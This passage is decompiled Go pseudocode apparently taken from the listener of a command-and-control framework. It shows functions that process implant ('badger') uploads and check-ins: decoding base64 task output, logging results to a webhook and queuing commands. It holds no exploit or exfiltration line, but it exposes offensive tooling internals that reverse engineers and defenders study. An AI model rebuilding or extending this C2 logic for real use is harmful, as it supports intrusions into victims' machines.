        v10 = runtime.gcWriteBarrier2();
        v39 = v87;
        *v10 = v87;
        v10[1] = (void *)v38[1];
      }
      else
      {
        v39 = v87;
      }
      v38[1] = v39;
      v40 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v40 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v40);
    }
    else
    {
      v120 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]uint8`, qword_B591D8, "upload", 6);
      if ( v120._1 != 0 )
      {
        runtime.concatstring3(v78, *(_QWORD *)v120._0, *(_QWORD *)(v120._0 + 8LL), &unk_910A68, 1, v89, v70);
        v128 = runtime.stringtoslicebyte(v79);
        if ( v105 != 0 )
        {
          v122 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v128._0, v128._1, v128._2);
          v123 = runtime.concatstring3(0, v103, v105, &unk_90EFE0, 1, v122._0, v122._1);
          v47 = v123._0;
          v46 = v123._1;
        }
        else
        {
          v121 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v128._0, v128._1, v128._2);
          v47 = v121._0;
          v46 = v121._1;
        }
      }
      else
      {
        v46 = v105;
        v47 = v103;
      }
      v77 = v46;
      v94[1] = v47;
      v48 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v86, "offset", 6);
      *v48 = &RTYPE_int64;
      if ( dword_B89DB0 != 0 )
      {
        v49 = (void *)v48[1];
        *runtime.gcWriteBarrier1() = v49;
      }
      v48[1] = &unk_910A88;
      v50 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v87, v85, v65);
      *v50 = v67;
      if ( dword_B89DB0 != 0 )
      {
        v52 = runtime.gcWriteBarrier2();
        v51 = v86;
        *v52 = v86;
        v52[1] = (void *)v50[1];
      }
      else
      {
        v51 = v86;
      }
      v50[1] = v51;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v53 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59018, v99, v101);
      *v53 = &`RTYPE_map[string]interface {}`;
      if ( dword_B89DB0 != 0 )
      {
        v10 = runtime.gcWriteBarrier2();
        v54 = v87;
        *v10 = v87;
        v10[1] = (void *)v53[1];
      }
      else
      {
        v54 = v87;
      }
      v53[1] = v54;
      v55 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v55 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v55);
    }
    v60 = 0;
    v6 = v65;
    v25 = v85;
    v61 = v70;
    v7 = v89;
    v26 = v77;
    v27 = v94[1];
    goto LABEL_82;
  }
  v26 = v105;
  v27 = v103;
LABEL_95:
  v94[2] = v27;
  v94[3] = v26;
  runtime.deferreturn(v60, v61, v6, v26, v7, v27, v8, v9, (_DWORD)v10);
  result._1 = v94[3];
  result._0 = v94[2];
  return result;
}


/* ---- main.process_badger_upload.func1  @ ./brute_listener_api.go:1463  ---- */


/* ---- main.process_badger_upload.func2  @ ./brute_listener_api.go:1483  ---- */


/* ---- main.process_badger_upload.func3  @ ./brute_listener_api.go:1497  ---- */


/* ---- main.process_badger_upload.func4  @ ./brute_listener_api.go:1512  ---- */


/* ---- main.process_badger_checkin  @ ./brute_listener_api.go:1535  ---- */
// main.process_badger_checkin
_2__QWORDs __golang main.process_badger_checkin(
        __int64 a1,
        __int64 *a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11)
{
  __int64 v11; // r14
  unsigned __int64 v12; // rdx
  uint8 *v13; // rsi
  signed __int64 v14; // rcx
  signed __int64 v15; // r8
  __int64 v16; // rcx
  unsigned __int64 v17; // r9
  uint8 *v18; // r10
  unsigned __int64 v19; // rbx
  uint8 *v20; // rax
  __int64 v21; // rax
  unsigned __int64 v22; // rdx
  __int64 v23; // rsi
  unsigned __int64 v24; // rcx
  unsigned __int64 v25; // rbx
  unsigned __int64 v26; // rdi
  __int64 v27; // rax
  uint8 *v28; // rdx
  void **v29; // r11
  unsigned __int64 v30; // rax
  uint8 *v31; // rcx
  unsigned __int32 v32; // edx
  RTYPE *v33; // rdx
  __int64 v34; // rbx
  bool v35; // zf
  __int64 v36; // rdx
  __int64 v37; // rbx
  __int64 v38; // rax
  __int64 v39; // rcx
  __int64 v40; // rbx
  __int64 v41; // rax
  __int64 v42; // rcx
  __int64 v43; // rcx
  __int64 v44; // rdi
  _QWORD *v45; // rax
  void *v46; // rcx
  void **v47; // r11
  __int64 v48; // rbx
  uint8 *v49; // rcx
  void **v50; // r11
  uint8 *v51; // rcx
  void **v52; // r11
  _QWORD *v53; // rax
  __int64 v54; // rbx
  unsigned __int64 v55; // rcx
  __int64 v56; // rbx
  __int64 v57; // rcx
  unsigned __int32 v58; // edx
  char v59; // dl
  _QWORD *v60; // rax
  _QWORD *v61; // rax
  void *v62; // rcx
  _QWORD *v63; // rax
  __int64 v64; // rdx
  void **v65; // r11
  _QWORD *v66; // rax
  _QWORD *v67; // rax
  __int64 v68; // rbx
  __int64 v69; // rax
  void **v70; // rax
  __int64 v71; // rcx
  __int64 v72; // rdi
  void **v73; // rax
  void *v74; // rsi
  void **v75; // r11
  __int64 v76; // rbx
  __int64 v77; // rcx
  __int64 v78; // rax
  __int64 v79; // rbx
  __int64 v80; // rcx
  __int64 v81; // rdi
  _QWORD *v82; // rax
  void *v83; // rcx
  void **v84; // r11
  _QWORD *v85; // rax
  void *v86; // rdx
  _QWORD *v87; // rax
  void *v88; // rsi
  _QWORD *v89; // rax
  void *v90; // rsi
  _QWORD *v91; // rax
  __int64 v92; // rcx
  void **v93; // r11
  __int64 v94; // rbx
  void *v95; // rdx
  void **v96; // r11
  __int64 v97; // rbx
  __int64 v98; // rax
  __int64 v99; // rax
  RTYPE *v100; // rdx
  __int64 v101; // r10
  __int64 v102; // rbx
  bool v103; // zf
  __int64 v104; // rax
  unsigned __int8 v105; // r8
  __int64 v106; // rax
  uint8 **v107; // r10
  uint8 *v108; // r11
  __int64 v109; // r10
  __int64 v110; // rbx
  bool v111; // zf
  uint8 *v112; // rdx
  void **v113; // r11
  uint8 *v114; // rdx
  void **v115; // r11
  uint8 *v116; // rbx
  void **v117; // r11
  uint8 *v118; // rsi
  void **v119; // r11
  __int64 v120; // rsi
  char v121; // al
  uint8 *v122; // rcx
  void **v123; // r11
  __int64 v124; // rax
  signed __int64 v125; // rbx
  unsigned __int64 v126; // rbx
  unsigned __int64 v127; // rcx
  char v128; // bl
  __int64 v131; // rax
  __int64 v132; // rbx
  __int64 v133; // rax
  __int64 v134; // rbx
  __int64 v135; // rcx
  unsigned __int8 v136; // [rsp+4Eh] [rbp-3A2h]
  char v137; // [rsp+4Fh] [rbp-3A1h]
  __int64 v138; // [rsp+50h] [rbp-3A0h]
  unsigned __int64 v139; // [rsp+60h] [rbp-390h]
  __int64 v140; // [rsp+68h] [rbp-388h]
  __int64 v141; // [rsp+70h] [rbp-380h]
  __int64 v142; // [rsp+78h] [rbp-378h]
  __int64 v143; // [rsp+88h] [rbp-368h]
  __int64 v144; // [rsp+90h] [rbp-360h] BYREF
  unsigned __int64 v145; // [rsp+98h] [rbp-358h]
  __int64 v146; // [rsp+A0h] [rbp-350h]
  unsigned __int64 v147; // [rsp+A8h] [rbp-348h]
  __int64 v148; // [rsp+B0h] [rbp-340h]
  __int64 v149; // [rsp+B8h] [rbp-338h]
  __int64 v150; // [rsp+C0h] [rbp-330h]
  __int64 v151; // [rsp+C8h] [rbp-328h]
  unsigned __int64 v152; // [rsp+D0h] [rbp-320h]
  __int64 v153; // [rsp+D8h] [rbp-318h]
  RTYPE *v154; // [rsp+E0h] [rbp-310h]
  RTYPE *v155; // [rsp+E8h] [rbp-308h]
  __int64 v156; // [rsp+F0h] [rbp-300h]
  unsigned __int64 v157; // [rsp+F8h] [rbp-2F8h]
  void *v158; // [rsp+100h] [rbp-2F0h]
  char v159[32]; // [rsp+108h] [rbp-2E8h] BYREF
  char v160[32]; // [rsp+128h] [rbp-2C8h] BYREF
  char v161[32]; // [rsp+148h] [rbp-2A8h] BYREF
  char v162[32]; // [rsp+168h] [rbp-288h] BYREF
  __int64 v163; // [rsp+188h] [rbp-268h]
  void *v164; // [rsp+190h] [rbp-260h]
  void *v165; // [rsp+198h] [rbp-258h]
  uint8 *v166; // [rsp+1A0h] [rbp-250h]
  __int64 v167; // [rsp+1A8h] [rbp-248h]
  __int64 v168; // [rsp+1B0h] [rbp-240h]
  uint8 *v169; // [rsp+1B8h] [rbp-238h]
  __int64 v170; // [rsp+1C0h] [rbp-230h]
  uint8 *v171; // [rsp+1C8h] [rbp-228h]
  __int64 v172; // [rsp+1D0h] [rbp-220h]
  __int64 v173; // [rsp+1D8h] [rbp-218h]
  __int64 v174; // [rsp+1E0h] [rbp-210h]
  uint8 *v175; // [rsp+1E8h] [rbp-208h]
  __int64 v176; // [rsp+1F0h] [rbp-200h]
  __int64 v177; // [rsp+1F8h] [rbp-1F8h]
  __int64 v178; // [rsp+200h] [rbp-1F0h]
  __int64 v179; // [rsp+208h] [rbp-1E8h]
  void *v180; // [rsp+210h] [rbp-1E0h]
  __int64 v181; // [rsp+218h] [rbp-1D8h]
  uint8 *v182; // [rsp+220h] [rbp-1D0h]
  __int64 v183; // [rsp+228h] [rbp-1C8h]
  uint8 *v184; // [rsp+230h] [rbp-1C0h]
  __int128 v185; // [rsp+238h] [rbp-1B8h] BYREF
  __int128 v186; // [rsp+248h] [rbp-1A8h] BYREF
  __int128 v187; // [rsp+258h] [rbp-198h]
  __int128 v188; // [rsp+268h] [rbp-188h]
  _QWORD v189[12]; // [rsp+278h] [rbp-178h] BYREF
  _BYTE v190[280]; // [rsp+2D8h] [rbp-118h] BYREF
  __int64 v191; // [rsp+408h] [rbp+18h]
  __int64 v192; // [rsp+408h] [rbp+18h]
  __int64 *v193; // [rsp+410h] [rbp+20h]
  __int64 *v194; // [rsp+410h] [rbp+20h]
  __int64 v195; // [rsp+418h] [rbp+28h]
  __int64 v196; // [rsp+418h] [rbp+28h]
  __int64 v197; // [rsp+420h] [rbp+30h]
  __int64 v198; // [rsp+428h] [rbp+38h]
  __int64 v199; // [rsp+430h] [rbp+40h]
  __int64 v200; // [rsp+438h] [rbp+48h]
  __int64 v201; // [rsp+440h] [rbp+50h]
  `struct { F uintptr; .autotmp_110 string }` *v202; // 0:rax.8
  $32A4245DB8AED97C8C0E79D795C32F8B *v203; // 0:rax.8
  $45FAB349290D00FEA1A25D7E85573B83 *v204; // 0:rax.8
  $DF813A659B3C1051B9B10274EDC0918A *v205; // 0:rax.8
  `struct { F uintptr; .autotmp_115 string }` *v206; // 0:rax.8
  _2__DWORDs v207; // 0:kr18_8.8
  _2__QWORDs v208; // 0:kr80_16.16
  _2__QWORDs v209; // 0:krA0_16.16
  _2__QWORDs v210; // 0:krB0_16.16
  _2__QWORDs v211; // 0:kr120_16.16
  _2__QWORDs v212; // 0:kr130_16.16
  _2__QWORDs v213; // 0:kr140_16.16
  _2__QWORDs v214; // 0:kr150_16.16
  _2__QWORDs v215; // 0:kr180_16.16
  _2__QWORDs v216; // 0:kr190_16.16
  _2__QWORDs v217; // 0:kr1A0_16.16
  _2__QWORDs v218; // 0:kr1B0_16.16
  _2__QWORDs v219; // 0:kr1C0_16.16
  _2__QWORDs v220; // 0:kr1D0_16.16
  _3__QWORDs v221; // 0:kr00_24.24
  _3__QWORDs v222; // 0:kr60_24.24
  _3__QWORDs v223; // 0:krC0_24.24
  _3__QWORDs v224; // 0:krE8_24.24
  _3__QWORDs v225; // 0:kr100_24.24
  _3__QWORDs v226; // 0:kr160_24.24
  _4__QWORDs v227; // 0:kr20_32.32
  _2__QWORDs result; // 0:rax.8,8:rbx.8

  while ( (unsigned __int64)&v144 <= *(_QWORD *)(v11 + 16) )
  {
    v192 = a1;
    v194 = a2;
    v196 = a3;
    v197 = a4;
    v198 = a5;
    v199 = a6;
    v200 = a7;
    v201 = a8;
    runtime.morestack_noctxt(a1);
    a1 = v192;
    a2 = v194;
    a3 = v196;
    a4 = v197;
    a5 = v198;
    a6 = v199;
    a7 = v200;
    a8 = v201;
  }
  v193 = a2;
  v195 = a3;
  if ( a8 == 0 )
  {
    v12 = 0;
    v13 = nullptr;
    goto LABEL_20;
  }
  v191 = a1;
  v221 = strings.genSplit(a7, a8, &unk_90EFE0, 1, 0, -1);
  v124 = v221._0;
  v125 = v221._1;
  v163 = v221._0;
  v14 = 0;
  v12 = 0;
  v13 = nullptr;
  while ( v125 > v14 )
  {
    v15 = v14;
    v16 = 16 * v14;
    v17 = *(_QWORD *)(v124 + v16 + 8);
    v18 = *(uint8 **)(v124 + v16);
    if ( v17 == 0 )
      goto LABEL_5;
    v158 = (void *)v15;
    v157 = v17;
    v184 = v18;
    v145 = v12;
    v171 = v13;
    v227 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v18, v17);
    if ( v227._3 != 0 )
    {
      v185 = 0;
      v27 = runtime.convTstring(v184, v157);
      *(_QWORD *)&v185 = &RTYPE_string;
      *((_QWORD *)&v185 + 1) = v27;
      v208 = fmt.Sprintf("Error parsing response: %s", 26, &v185, 1, 1);
      v156 = v208._1;
      v183 = v208._0;
      v202 = (`struct { F uintptr; .autotmp_110 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_110 string }`);
      v202->.F = (uintptr)main.process_badger_checkin.func1;
      v202->.autotmp_110.len = v156;
      if ( dword_B89DB0 != 0 )
      {
        v29 = runtime.gcWriteBarrier1();
        v28 = (uint8 *)v183;
        *v29 = (void *)v183;
      }
      else
      {
        v28 = (uint8 *)v183;
      }
      v202->.autotmp_110.str = v28;
      runtime.newproc(v202);
      v30 = v157;
      v31 = v184;
      goto LABEL_18;
    }
    if ( (__int64)v227._1 < 4 )
    {
      v19 = v145;
      v20 = v171;
      goto LABEL_187;
    }
    v177 = v227._0;
    v152 = v227._1;
    if ( main.DecodeUTF16(v227._0, v227._1, v227._2)._2 != 0 )
    {
      v157 = v152 >> 1;
      v148 = (v152 >> 1) + 1;
      v21 = runtime.makeslice(&RTYPE_uint8, v148, v148);
      v22 = v148;
      v23 = v177;
      v24 = v152;
      v25 = 0;
      v26 = 0;
      while ( (__int64)v24 > (__int64)v25 )
      {
        if ( v24 <= v25 )
          runtime.panicIndex(v25, v25, v24);
        if ( v26 >= v22 )
          runtime.panicIndex(v26, v25, v22);
        *(_BYTE *)(v21 + v26) = *(_BYTE *)(v23 + v25);
        v25 += 2LL;
        ++v26;
      }
      if ( v157 > v22 )
        runtime.panicSliceAcap(v21, v25, v157);
      v126 = v157;
      v127 = v22;
    }
    else
    {
      v222 = runtime.stringtoslicebyte(v162);
      v21 = v222._0;
      v126 = v222._1;
      v127 = v222._2;
    }
    v148 = v127;
    v147 = v126;
    v173 = v21;
    v214 = runtime.slicebytetostring(0, v21, v126);
    if ( v214._1 < 4u )
      runtime.panicSliceAlen(v214._0, v214._1, 4);
    if ( v147 < 5 )
      runtime.panicSliceB(5, v214._1);
    v175 = (uint8 *)v214._0;
    v215 = runtime.slicebytetostring(0, v173 + (((5 - v148) >> 63) & 5uLL), v147 - 5);
    v174 = v215._0;
    v149 = v215._1;
    v216 = strconv.ParseInt(v175, 4, 16, 64);
    if ( v216._1 != 0 )
    {
      v97 = 0;
      v98 = 0;
    }
    else
    {
      if ( v195 == 0 )
        runtime.panicIndex(0, 0, 0);
      v220 = main.process_badger_output(a10, a11, v216._0, *v193, v193[1], v174, v149);
      v98 = v220._0;
      v97 = v220._1;
    }
    if ( v97 != 6 || *(_DWORD *)v98 != 1869506409 || *(_WORD *)(v98 + 4) != 25970 )
    {
      if ( v97 == 0 )
      {
        v219 = runtime.concatstring2(0, "Cannot parse badger output: ", 28, v175, 4);
        v157 = v219._1;
        v184 = (uint8 *)v219._0;
        v206 = (`struct { F uintptr; .autotmp_115 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_115 string }`);
        v206->.F = (uintptr)main.process_badger_checkin.func3;
        v206->.autotmp_115.len = v157;
        if ( dword_B89DB0 != 0 )
        {
          v123 = runtime.gcWriteBarrier1();
          v122 = v184;
          *v123 = v184;
        }
        else
        {
          v122 = v184;
        }
        v206->.autotmp_115.str = v122;
        runtime.newproc(v206);
        v19 = v145;
        v20 = v171;
        goto LABEL_187;
      }
      v143 = v97;
      v169 = (uint8 *)v98;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v99 = runtime.mapaccess1_faststr(
              &`RTYPE_map[string]interface {}`,
              qword_B590F8,
              *(_QWORD *)(v191 + 16),
              *(_QWORD *)(v191 + 24));
      v100 = *(RTYPE **)v99;
      if ( *(RTYPE **)v99 == &`RTYPE_map[string]interface {}` )
        v101 = *(_QWORD *)(v99 + 8);
      else
        v101 = 0;
      v167 = v101;
      v102 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v102 != 0 )
      {
        v155 = v100;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v102);
        v100 = &`RTYPE_map[string]interface {}`;
        v103 = v155 == &`RTYPE_map[string]interface {}`;
        v101 = v167;
      }
      else
      {
        v103 = v100 == &`RTYPE_map[string]interface {}`;
      }
      if ( v103 )
      {
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        {
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
          v101 = v167;
        }
        v104 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v101, "badger_log", 10);
        v155 = *(RTYPE **)v104;
        if ( v155 == &RTYPE_bool )
          v105 = **(_BYTE **)(v104 + 8);
        else
          v105 = 0;
        v136 = v105;
        v106 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v167, "webhook_host", 12);
        v100 = *(RTYPE **)v106;
        if ( *(RTYPE **)v106 == &RTYPE_string )
        {
          v107 = *(uint8 ***)(v106 + 8);
          v108 = *v107;
          v109 = (__int64)v107[1];
        }
        else
        {
          v108 = nullptr;
          v109 = 0;
        }
        v142 = v109;
        v166 = v108;
        v110 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v110 != 0 )
        {
          v154 = v100;
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v110);
          v111 = v155 == &RTYPE_bool;
          v100 = v154;
        }
        else
        {
          v111 = v155 == &RTYPE_bool;
        }
        if ( v111 && v100 == &RTYPE_string )
        {
          v100 = (RTYPE *)v136;
          if ( v136 != 0 )
          {
            if ( v195 == 0 )
              runtime.panicIndex(0, v110, 0);
            v184 = (uint8 *)*v193;
            v157 = v193[1];
            v205 = ($DF813A659B3C1051B9B10274EDC0918A *)runtime.newobject(&RTYPE_$DF813A659B3C1051B9B10274EDC0918A);
            v205->.F = (uintptr)main.process_badger_checkin.func2;
            v205->.autotmp_111.len = v142;
            if ( dword_B89DB0 != 0 )
            {
              v113 = runtime.gcWriteBarrier1();
              v112 = v166;
              *v113 = v166;
            }
            else
            {
              v112 = v166;
            }
            v205->.autotmp_111.str = v112;
            v205->.autotmp_112.len = v157;
            if ( dword_B89DB0 != 0 )
            {
              v115 = runtime.gcWriteBarrier1();
              v114 = v184;
              *v115 = v184;
            }
            else
            {
              v114 = v184;
            }
            v205->.autotmp_112.str = v114;
            v205->.autotmp_113.len = v143;
            if ( dword_B89DB0 != 0 )
            {
              v117 = runtime.gcWriteBarrier1();
              v116 = v169;
              *v117 = v169;
            }
            else
            {
              v116 = v169;
            }
            v205->.autotmp_113.str = v116;
            v205->.autotmp_114.len = 4;
            if ( dword_B89DB0 != 0 )
            {
              v119 = runtime.gcWriteBarrier1();
              v118 = v175;
              *v119 = v175;
            }
            else
            {
              v118 = v175;
            }
            v205->.autotmp_114.str = v118;
            runtime.newproc(v205);
          }
        }
      }
      v120 = v143;
      if ( v143 >= 9 )
      {
        v121 = runtime.memequal(v169, "[*] Task-", 9);
        v120 = v143;
      }
      else
      {
        v121 = 0;
      }
      if ( v121 != 0 )
      {
        if ( strings.Index(10, v120, v100, " [Thread: ") >= 0 )
        {
          v218 = runtime.concatstring3(0, v171, v145, v169, v143, unk_90EFF0, 1);
          v20 = (uint8 *)v218._0;
          v19 = v218._1;
          goto LABEL_187;
        }
        v120 = v143;
      }
      v217 = runtime.concatstring3(0, v171, v145, v169, v120, stru_B4DDD0.str, stru_B4DDD0.len);
      v20 = (uint8 *)v217._0;
      v19 = v217._1;
LABEL_187:
      v31 = v20;
      v30 = v19;
LABEL_18:
      v125 = v221._1;
      v15 = (signed __int64)v158;
      v12 = v30;
      v13 = v31;
      v124 = v163;
      goto LABEL_5;
    }
    v124 = v163;
    v125 = v221._1;
    v15 = (signed __int64)v158;
    v12 = v145;
    v13 = v171;
LABEL_5:
    v14 = v15 + 1;
  }
  a3 = v195;
  a2 = v193;
LABEL_20:
  if ( v12 != 0 )
  {
    if ( a3 == 0 )
      runtime.panicIndex(0, a2, 0);
    main.badger_logger(v13, v12, *a2, a2[1], 0);
    a3 = v195;
    a2 = v193;
  }
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    a3 = v195;
    a2 = v193;
  }
  if ( a3 == 0 )
    runtime.panicIndex(0, a2, 0);
  v128 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]string`, qword_B590C0, *a2, a2[1])._1;
  v32 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v32 != 0 )
  {
    v137 = v128;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v32);
    v128 = v137;
  }
  if ( v128 != 0 )
  {
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v33 = *(RTYPE **)(runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B590C0, *v193, v193[1]) + 8);
    v34 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v34 != 0 )
    {
      v155 = v33;
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v34);
      v35 = v155 == nullptr;
    }
    else
    {
      v35 = v33 == nullptr;
    }
    if ( v35 )
    {
      v41 = 0;
      v42 = 0;
    }
    else
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v36 = *(_QWORD *)(runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B590C0, *v193, v193[1]) + 8);
      v153 = v36;
      v37 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v37 != 0 )
      {
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v37);
        v36 = v153;
      }
      v38 = 0;
      v39 = 0;
      v40 = 0;
      while ( 1 )
      {
        v138 = v39;
        v168 = v40;
        if ( v38 >= v36 )
          break;
        v139 = v38;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v53 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string][]string`, qword_B590C0, *v193, v193[1]);
        v55 = v53[1];
        if ( v139 >= v55 )
          runtime.panicIndex(v139, v54, v55);
        v56 = *(_QWORD *)(16 * v139 + *v53);
        v57 = *(_QWORD *)(16 * v139 + *v53 + 8);
        v58 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( v58 != 0 )
        {
          v146 = v57;
          v172 = v56;
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v58);
        }
        v226 = runtime.stringtoslicebyte(v161);
        v133 = v226._0;
        v134 = v226._1;
        v135 = v226._2;
        if ( v226._1 == 0 )
          runtime.panicIndex(0, 0, 0);
        if ( *(_BYTE *)v226._0 == 3 )
        {
          if ( v226._1 <= 1u )
            runtime.panicIndex(1, v226._1, 1);
          v59 = *(_BYTE *)(v226._0 + 1LL);
          if ( v59 == 7 || v59 == 8 )
          {
            v150 = v226._1;
            v151 = v226._2;
            v176 = v226._0;
            if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
              `sync.(*Mutex).lockSlow`(&stru_B898E8);
            v60 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v193, v193[1]);
            if ( (RTYPE *)*v60 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v60, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v61 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v60[1], "dead", 4);
            *v61 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v62 = (void *)v61[1];
              *runtime.gcWriteBarrier1() = v62;
            }
            v61[1] = &unk_B2D6C8;
            v179 = runtime.makemap_small(v61);
            v181 = runtime.makemap_small(v179);
            v63 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v179, *v193, v193[1]);
            *v63 = &`RTYPE_map[string]interface {}`;
            if ( dword_B89DB0 != 0 )
            {
              v65 = runtime.gcWriteBarrier2();
              v64 = v181;
              *v65 = (void *)v181;
              v65[1] = (void *)v63[1];
            }
            else
            {
              v64 = v181;
            }
            v63[1] = v64;
            v66 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v179, *v193, v193[1]);
            if ( (RTYPE *)*v66 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v66, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v184 = (uint8 *)v66[1];
            v67 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v193, v193[1]);
            if ( (RTYPE *)*v67 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v67, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v68 = v67[1];
            memset(v189, 0, sizeof(v189));
            v69 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v68, v189);
            while ( v189[0] != 0 )
            {
              v141 = *(_QWORD *)v189[1];
              v80 = *(_QWORD *)v189[0];
              v81 = *(_QWORD *)(v189[0] + 8LL);
              v165 = *(void **)(v189[1] + 8LL);
              v82 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v184, v80, v81);
              *v82 = v141;
              if ( dword_B89DB0 != 0 )
              {
                v84 = runtime.gcWriteBarrier2();
                v83 = v165;
                *v84 = v165;
                v84[1] = (void *)v82[1];
              }
              else
              {
                v83 = v165;
              }
              v82[1] = v83;
              v69 = runtime.mapiternext(v189);
            }
            v178 = runtime.makemap_small(v69);
            v85 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v178, "access", 6);
            *v85 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v86 = (void *)v85[1];
              *runtime.gcWriteBarrier1() = v86;
            }
            v85[1] = &unk_B2D6C8;
            v87 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v178, "status", 6);
            *v87 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v88 = (void *)v87[1];
              *runtime.gcWriteBarrier1() = v88;
            }
            v87[1] = &unk_B2D6C8;
            v89 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v178, "task", 4);
            *v89 = &RTYPE_int;
            if ( dword_B89DB0 != 0 )
            {
              v90 = (void *)v89[1];
              *runtime.gcWriteBarrier1() = v90;
            }
            v89[1] = &unk_910AF0;
            v91 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v178, "badgers", 7);
            *v91 = &`RTYPE_map[string]interface {}`;
            if ( dword_B89DB0 != 0 )
            {
              v93 = runtime.gcWriteBarrier2();
              v92 = v179;
              *v93 = (void *)v179;
              v93[1] = (void *)v91[1];
            }
            else
            {
              v92 = v179;
            }
            v91[1] = v92;
            v94 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
            if ( (_DWORD)v94 != 0 )
              `sync.(*Mutex).unlockSlow`(&stru_B898E8, v94);
            v204 = ($45FAB349290D00FEA1A25D7E85573B83 *)runtime.newobject(&RTYPE_$45FAB349290D00FEA1A25D7E85573B83);
            v204->.F = (uintptr)main.process_badger_checkin.func4;
            if ( dword_B89DB0 != 0 )
            {
              v96 = runtime.gcWriteBarrier1();
              v95 = (void *)v178;
              *v96 = (void *)v178;
            }
            else
            {
              v95 = (void *)v178;
            }
            v204->.autotmp_116 = v95;
            runtime.newproc(v204);
            v133 = v176;
            v135 = v151;
            v134 = v150;
          }
        }
        v212 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v133, v134, v135);
        v213 = runtime.concatstring3(0, v168, v138, v212._0, v212._1, &unk_90EFE0, 1);
        v39 = v213._1;
        v40 = v213._0;
        v38 = v139 + 1;
        v36 = v153;
      }
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
